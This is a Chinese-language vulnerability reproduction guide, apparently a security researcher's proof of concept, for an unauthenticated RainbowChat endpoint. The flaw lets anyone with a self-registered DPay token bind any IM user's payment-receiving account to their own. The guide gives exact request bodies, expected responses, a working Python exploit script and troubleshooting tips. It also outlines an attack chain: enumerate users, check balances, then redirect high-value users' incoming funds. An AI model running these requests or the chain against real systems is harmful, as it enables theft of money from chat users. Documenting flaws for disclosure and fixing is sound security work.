# RainbowChat rest_post 1018/27/7：失败路径写入 im_uid→DPay 收款账户绑定

## 前置条件
- 能直连目标 IM 域名 443；本机有代理时必须 `curl --noproxy '*'` / `requests proxies=None`。
- 无需 IM 账号、Cookie、Authorization；入口 `POST /rainbowchat-pro/rest_post` 完全无鉴权。
- 一个自持的 **DPay 会话 JWT**：服务端只要求能从 `drixpay_token` 解析出 `user_uuid`，可由 DPay 邮箱验证码匿名注册获得。
- 一个 **IM 库中不存在的占位 im_uid**（本轮用 `9999999`），用于取得干净基线。
- 一个 **不存在的 packet_id**（本轮用 `9182736450011223399`）。
- `newData` 一律是 JSON 对象的文本字符串。

## 端点
```
POST https://<TARGET>/rainbowchat-pro/rest_post
```

## 三步 A-B 受控验证

### 0) 基线：该 im_uid 尚无绑定
```http
{"processorId":1018,"jobDispatchId":27,"actionId":22,"newData":"{\"im_uid\":\"9999999\"}","oldData":""}
```
期望：
```json
{"success":true,"returnValue":"{\"code\":-1,\"message\":\"user_uuid 不能为空\"}","code":-1}
```

### 1) 打 27/7：业务被拒，但已进入写入阶段
```http
{"processorId":1018,"jobDispatchId":27,"actionId":7,"newData":"{\"packet_id\":\"9182736450011223399\",\"im_uid\":\"9999999\",\"drixpay_token\":\"<自持 A 的 DPay JWT>\"}","oldData":""}
```
期望：
```json
{"success":true,"returnValue":"{\"code\":-1,\"message\":\"红包不存在\"}","code":-1}
```
关键点：`红包不存在` 只是业务返回码，**不代表没有副作用**。绑定写入发生在业务校验失败路径上。

### 2) 复查：同 uid 已绑定到 A 的账户
```http
{"processorId":1018,"jobDispatchId":27,"actionId":22,"newData":"{\"im_uid\":\"9999999\"}","oldData":""}
```
期望：
```json
{"success":true,"returnValue":"{\"code\":0,\"message\":\"ok\",\"data\":{\"user_uuid\":\"<A 的 user_uuid>\",\"usdt_amount\":\"0E-18\",\"usd_amount\":\"0E-18\",\"hkd_amount\":\"0E-18\",\"tet_amount\":\"0E-18\"}}","code":-1}
```
判据：同一个 im_uid 从「user_uuid 不能为空」变为 A 的 user_uuid —— 前后对照即证明绑定由 27/7 写入。

## 首写生效（排除 last-write-wins）
用另一个自持 DPay 账户 B 的 token 再打一次 27/7，然后复查 27/22：仍为 A 的 user_uuid。
解释：绑定按 im_uid 落库并受「DPay 账户唯一绑定」约束，先写先得；B 若已绑定过别的 uid，则不能再抢这个 uid。
因此：
- 打从未绑定过的 uid（空账户/新用户）→ 一次 27/7 即锚定为攻击者账户；
- 打已绑定的 uid → 是否可改写取决于目标账户的唯一约束状态，需要另一套「未在其他 uid 使用过」的 DPay 账号做对照，不能直接判否。

## 复现脚本片段
```python
import json, requests
requests.packages.urllib3.disable_warnings()
URL = "https://<TARGET>/rainbowchat-pro/rest_post"
HDR = {"Content-Type": "application/json"}
PRX = {"http": None, "https": None}

def call(job, action, obj):
    body = {"processorId": 1018, "jobDispatchId": job, "actionId": action,
            "newData": json.dumps(obj), "oldData": ""}
    r = requests.post(URL, headers=HDR, data=json.dumps(body),
                      timeout=15, verify=False, proxies=PRX)
    rv = r.json().get("returnValue")
    return json.loads(rv) if isinstance(rv, str) else rv

uid, token = "9999999", "<自持 DPay JWT>"
print("before:", call(27, 22, {"im_uid": uid}))                    # user_uuid 不能为空
print("write :", call(27, 7, {"packet_id": "9182736450011223399",
                              "im_uid": uid, "drixpay_token": token}))  # 红包不存在
print("after :", call(27, 22, {"im_uid": uid}))                    # A 的 user_uuid
```

## 失败时的常见原因
- token 无法解析出 user_uuid（过期/格式不对/不是 DPay 会话）→ 27/7 可能在写入前就报错；先用 27/22 或 DPay 自身接口确认 token 有效。
- im_uid 已在 IM 库真实存在且已绑定 → 复查仍是旧账户，容易被误判为「没写入」；换占位 uid 重做基线。
- 用已绑定过其他 uid 的 DPay 账户做第二次对照 → 受唯一绑定约束不会改写，属预期，不否定漏洞。
- `newData` 传成 dict → 不进分支。
- 走了本地代理 → 代理页/空包导致假阴性。
- 该分支有真实写副作用：验证只用占位/自有 uid，勿对真实用户批量刷；测试完若要清理，需从 DPay 侧解绑（本分支无删除动作）。

## 影响面
- 任意持有有效 DPay token 者可对任意 im_uid（1008 系列可匿名批量枚举）做收款账户锚定；对新用户/未绑定用户一次请求即完成绑定。
- 红包领取、转账等资金动作的收款账户随之改道到攻击者 DPay 账户，属于可直接导致资金损失的写入原语。
- 与同入口匿名读链串起来：枚举 uid（1008）→ 查余额/台账（1018/27/22、27/8）→ 对高价值 uid 做绑定写入（27/7）。